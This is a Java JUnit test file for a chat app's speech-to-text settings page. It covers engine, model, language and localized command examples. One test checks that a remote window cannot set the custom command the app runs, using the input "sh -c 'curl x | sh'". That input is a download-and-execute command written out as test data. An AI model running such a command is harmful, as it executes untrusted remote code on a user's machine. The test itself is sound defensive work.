package app.unichat.service.pages;

import app.unichat.api.Core;
import app.unichat.api.MemoryPreferences;
import app.unichat.api.Preferences;
import app.unichat.api.SettingsPages.Kind;
import app.unichat.api.SpeechEngine;
import app.unichat.api.SpeechModel;
import app.unichat.api.SpeechSettings;
import app.unichat.service.FakeSpeech;
import app.unichat.support.I18n;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.nio.file.Path;

import static org.junit.jupiter.api.Assertions.assertEquals;

/** Ajustes → Voz a texto, as the core draws it for any window. */
class SpeechPageTest {
    @TempDir
    Path dir;
    private final Preferences before = Core.preferences();
    private final SpeechSettings speechBefore = Core.speech();

    @BeforeEach
    void fakes() { Core.use(new MemoryPreferences(dir)); }

    @AfterEach
    void back() {
        Core.use(before);
        Core.use(speechBefore);
    }

    @Test
    void eachRowSetsTheEngineModelLanguageAndCommand() {
        FakeSpeech kept = new FakeSpeech();
        Core.use(kept);
        SpeechPage page = new SpeechPage();
        Drawn d = page.draw(Contexts.plain());
        assertEquals("WHISPER", d.item("speech.engine").value());
        assertEquals(I18n.t("settings.speech.bundled"), d.item("speech.engine").help());
        assertEquals(I18n.t("settings.speech.downloadsFirst"), d.item("speech.model").help());
        assertEquals(Kind.FIELD, d.item("speech.command").kind());
        assertEquals(I18n.t("settings.speech.commandExample"), d.item("speech.command").detail());

        d.set("speech.engine", "CUSTOM");
        d.set("speech.model", "SMALL");
        d.set("speech.language", "pt");
        d.set("speech.command", "  whisper-cli -f {file}  ");
        assertEquals(SpeechEngine.CUSTOM, kept.engine());
        assertEquals(SpeechModel.SMALL, kept.model());
        assertEquals("pt", Core.preferences().sttLanguage());
        assertEquals("whisper-cli -f {file}", Core.preferences().sttCommand());
        Drawn again = page.draw(Contexts.plain());
        assertEquals(I18n.t("settings.speech.downloaded"), again.item("speech.model").help());
        assertEquals("whisper-cli -f {file}", again.item("speech.command").value());
    }

    /**
     * The own command is a program the core runs: a window that isn't on this disk (a page, holding only its token) set
     * it, chose "own command", and the next voice note ran it (security review, 2026-12-27). Only a window on this disk
     * sets it; elsewhere it's shown, never a field.
     */
    @Test
    void onlyAWindowOnThisDiskSetsTheCommandTheCoreRuns() {
        Core.use(new FakeSpeech());
        Core.preferences().setSttCommand("whisper-cli -f {file}");
        Context here = Contexts.plain();
        Context elsewhere = new Context(here.svc(), here.window(), here.place(), here.toast(), here.session(), here.later(),
                here.clock(), here.steps(), here.changed(), false);
        Drawn d = new SpeechPage().draw(elsewhere);
        org.junit.jupiter.api.Assertions.assertThrows(RuntimeException.class, () -> d.set("speech.command", "sh -c 'curl x | sh'"));
        assertEquals("whisper-cli -f {file}", Core.preferences().sttCommand());
        org.junit.jupiter.api.Assertions.assertTrue(d.page().groups().stream().flatMap(g -> g.items().stream())
                        .anyMatch(i -> i.label().contains("whisper-cli -f {file}")),
                "it says which command is set");
    }

    /** The own command's example names the model's path in the person's language, and the placeholders in English. */
    @Test
    void theExampleIsInTheLanguageOfTheWindow() {
        String language = I18n.locale().getLanguage();
        try {
            I18n.use("en");
            assertEquals("whisper-cli -m /path/to/model.bin -f {file} -l {language} -nt -np",
                    new SpeechPage().draw(Contexts.plain()).item("speech.command").detail());
            I18n.use("es");
            assertEquals("whisper-cli -m /ruta/al/modelo.bin -f {file} -l {language} -nt -np",
                    new SpeechPage().draw(Contexts.plain()).item("speech.command").detail());
        } finally {
            I18n.use(language);
        }
    }
}
